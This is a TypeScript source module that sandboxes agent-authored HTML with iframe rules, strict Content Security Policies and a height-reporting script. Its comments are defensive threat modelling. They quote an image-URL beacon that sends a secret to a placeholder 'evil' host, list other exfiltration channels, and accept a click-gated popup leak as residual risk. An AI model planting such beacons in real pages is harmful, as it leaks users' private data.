// Agent-authored HTML, rendered safely: the shared trust model behind every
// surface where an agent writes a document and the app displays it —
// the agent profile card (`src/lib/agents/profile-html.ts`,
// docs/plans/agent-profile-html.md) and the `show_html` chat block
// (docs/plans/show-html-tool.md).
//
// Safety comes from WHERE it renders, not what's in it: callers must put the
// composed document in `<iframe sandbox="allow-scripts" srcDoc={...}>` —
// never `allow-same-origin` — so it runs on an opaque origin (no app session,
// no cookies, no parent DOM). `composeSandboxedHtmlDoc` closes the last
// channel by prepending a no-network CSP: scripts and inline styles run, but
// nothing can be fetched and nothing can phone out; the worst case is a
// weird-looking box. `SandboxedHtmlFrame` is the one component that renders it.
//
// Shared by client (render) and server (write-path validation) — keep this
// module free of "server-only" and browser-only APIs.

import { embedThemeScript, type EmbedScheme } from "@/lib/projects/embed-theme";

/** UTF-8 byte length (every cap here is about storage/transfer size, not characters). */
export function htmlByteLength(html: string): number {
  return new TextEncoder().encode(html).length;
}

/**
 * Validate an agent-authored HTML document against a byte cap. `null` /
 * `undefined` / blank all mean "no document" (the caller decides whether that
 * clears a stored value or just renders nothing); a non-string or an oversized
 * document is rejected with a message suitable for returning verbatim from an
 * API route or tool error.
 *
 * `field` names the parameter in that message (e.g. `profileHtml`, `html`) and
 * `label` is the human-readable cap ("64 KB") so both callers can keep the
 * wording their prompts and tests already expect.
 */
export function validateSandboxedHtml(
  value: unknown,
  options: { maxBytes: number; field: string; label: string },
): { ok: true; html: string | null } | { ok: false; error: string } {
  if (value === null || value === undefined) return { ok: true, html: null };
  if (typeof value !== "string") {
    return { ok: false, error: `${options.field} must be a string or null` };
  }
  if (value.trim().length === 0) return { ok: true, html: null };
  const bytes = htmlByteLength(value);
  if (bytes > options.maxBytes) {
    return {
      ok: false,
      error: `${options.field} is too large (${bytes} bytes; max ${options.maxBytes} bytes / ${options.label}). Trim the document — inline everything, no external resources.`,
    };
  }
  return { ok: true, html: value };
}

/**
 * The CSP prepended to every composed document. With the iframe's opaque
 * origin this blocks ALL network (no fetch/XHR beacons, no external
 * images/fonts/frames); inline styles and scripts still run, and images work
 * only as `data:` URIs — agent-authored documents must be self-contained.
 */
export const SANDBOXED_HTML_CSP =
  "default-src 'none'; style-src 'unsafe-inline'; script-src 'unsafe-inline'; img-src data:;";

/**
 * The CSP served with a Project bundle's static assets — agent-authored `.html`
 * reports and the sibling files they load (see the assets route). Same goal as
 * {@link SANDBOXED_HTML_CSP}, one requirement more: those documents are real
 * files in a bundle, so relative `<script src>` / `<link>` / `<img>` must keep
 * working. Hence `'self'` where the composed-document policy says `'none'`.
 *
 * `'self'` resolves against the ORIGIN THE POLICY WAS SERVED FROM, not the
 * document's origin, so sibling loads still match under the `sandbox`
 * directive's opaque origin (verified in the browser, not assumed).
 *
 * Why the egress directives matter: a report can be fed live Table data over
 * the page view's postMessage bridge and can run read-only SQL through it
 * (docs/architecture/projects.md §4.3). Before that, a hostile document could
 * only leak what its author had baked in; now it can read the Project's Tables
 * at the READER's permission level. `connect-src 'none'` kills fetch/XHR/
 * WebSocket/sendBeacon, and pinning script/style/img/media to `'self'` closes
 * the GET-with-data-in-the-URL beacons (`new Image().src = evil + secret`).
 * `form-action` and `frame-src` close the same trick via a form post or a
 * nested frame.
 *
 * Residual, deliberately: `allow-popups` means a document can still navigate a
 * NEW window somewhere with data in the URL. Browsers require a user gesture
 * for that, so it is a click-to-exfiltrate path rather than a silent one, and
 * removing it would break reports that legitimately link out.
 *
 * `'unsafe-eval'` stays because charting libraries use `new Function`; it was
 * always allowed here, and dropping it would break existing reports without
 * closing an exfiltration channel.
 */
export const PROJECT_ASSET_CSP = [
  // Keep the sandbox tokens first — this header is what covers opening an
  // asset directly in a tab, which the iframe's `sandbox` attribute cannot.
  "sandbox allow-scripts allow-popups allow-popups-to-escape-sandbox allow-forms allow-modals allow-downloads",
  "default-src 'self' data: blob:",
  "script-src 'self' 'unsafe-inline' 'unsafe-eval' data: blob:",
  "style-src 'self' 'unsafe-inline' data:",
  "img-src 'self' data: blob:",
  "font-src 'self' data:",
  "media-src 'self' data: blob:",
  "connect-src 'none'",
  "form-action 'none'",
  "frame-src 'none'",
  "child-src 'none'",
  "base-uri 'none'",
].join("; ");

/**
 * postMessage type the composed document uses to report its content height to
 * the parent, so the iframe can auto-size instead of scrolling internally.
 * The parent must treat it as untrusted: verify `event.source` is the frame's
 * contentWindow and CLAMP the number (a hostile document can lie about its
 * height, but the worst case is a tall-or-short frame). The wire value keeps
 * its original profile-era name — it is internal to this module and its frame.
 */
export const SANDBOXED_HTML_HEIGHT_MESSAGE = "funfo:profile-height";

/**
 * Navigation request from a sandboxed document to its host.
 *
 * The frame is `sandbox="allow-scripts"` with no `allow-popups` and no
 * `allow-top-navigation`, so a plain `<a href>` inside one of these documents
 * silently does nothing — deliberately, because the HTML is agent-authored and
 * a document that could open arbitrary URLs is a phishing surface.
 *
 * This is the narrow way back: the document names a DESTINATION, never a URL,
 * and the host decides what (if anything) that means. A host that passes no
 * handler ignores the message entirely, so the capability is opt-in per
 * surface rather than granted to every agent-authored document.
 */
export const SANDBOXED_HTML_NAV_MESSAGE = "funfo:sandboxed-html-nav";

/** Longest destination name a host will even look at. */
export const SANDBOXED_HTML_NAV_TARGET_MAX = 32;

// Injected into every composed doc. Reports on load and on any content
// resize; `"*"` as target origin is required (the parent is a real origin,
// the frame is opaque) and safe — the payload is just a number. The root's
// scrollHeight is at least the CURRENT viewport height, so measuring it stops
// a frame from shrinking and feeds any host-side padding back into its next
// measurement. Use the layout boxes instead: the root includes body margins,
// while the body's scrollHeight also covers content overflowing its box.
const HEIGHT_REPORTER = `<script>(function(){
  var post=function(){try{
    var d=document.documentElement,b=document.body;
    var height=d.getBoundingClientRect().height;
    if(b){
      var box=b.getBoundingClientRect();
      height=Math.max(height,box.top+window.scrollY+Math.max(box.height,b.scrollHeight));
    }
    parent.postMessage({type:"${SANDBOXED_HTML_HEIGHT_MESSAGE}",height:Math.ceil(height)},"*");
  }catch(e){}};
  var ro=new ResizeObserver(post);
  ro.observe(document.documentElement);
  if(document.body)ro.observe(document.body);
  addEventListener("load",post);
})()</script>`;

/**
 * Wrap agent-authored HTML into the full document rendered via `srcDoc`.
 * Prepends the no-network CSP meta, stamps `class="dark"` on `<html>` when
 * the app theme is dark (so documents can style both themes with plain
 * `.dark`-scoped CSS, same convention as the app), and appends the height
 * reporter so the parent iframe can auto-size.
 *
 * `scheme` goes further, for a saved file that also styles itself for the
 * reader's system theme (the chat visual): the document then sees that scheme
 * in every way it can ask, as a Page embed does (`embedThemeScript`).
 */
export function composeSandboxedHtmlDoc(
  html: string,
  options: { dark?: boolean; overflow?: "auto" | "hidden"; headCss?: string | null; scheme?: EmbedScheme } = {},
): string {
  const htmlClass = options.dark ? ' class="dark"' : "";
  // "hidden": for natural-height surfaces where the parent page is the only
  // scroller — the frame is sized to the reported content height, so an
  // internal scrollbar is never legitimate (a stray one otherwise appears
  // whenever the measurement is a pixel short). "auto" (default): clamped
  // card surfaces, where content past the cap must scroll inside the frame.
  const overflowStyle =
    options.overflow === "hidden" ? "<style>html,body{overflow:hidden}</style>" : "";
  // Host-supplied CSS (today: the agent's accent tokens — see `profileAccentCss`).
  // In HEAD, so the document's own styles, which live in the body, override it
  // at equal specificity: this offers values, it does not impose them. `<` can
  // never appear in generated CSS and is the one character that would close the
  // element early, so a caller that ever passes something less controlled than
  // a token block still cannot inject markup.
  const headStyle = options.headCss
    ? `<style>${options.headCss.replace(/</g, "")}</style>`
    : "";
  return `<!doctype html>
<html${htmlClass}>
<head>
<meta charset="utf-8">
<meta http-equiv="Content-Security-Policy" content="${SANDBOXED_HTML_CSP}">
<meta name="viewport" content="width=device-width, initial-scale=1">
${options.scheme ? embedThemeScript(options.scheme) : ""}${headStyle}${overflowStyle}</head>
<body>
${html}
${HEIGHT_REPORTER}
</body>
</html>`;
}
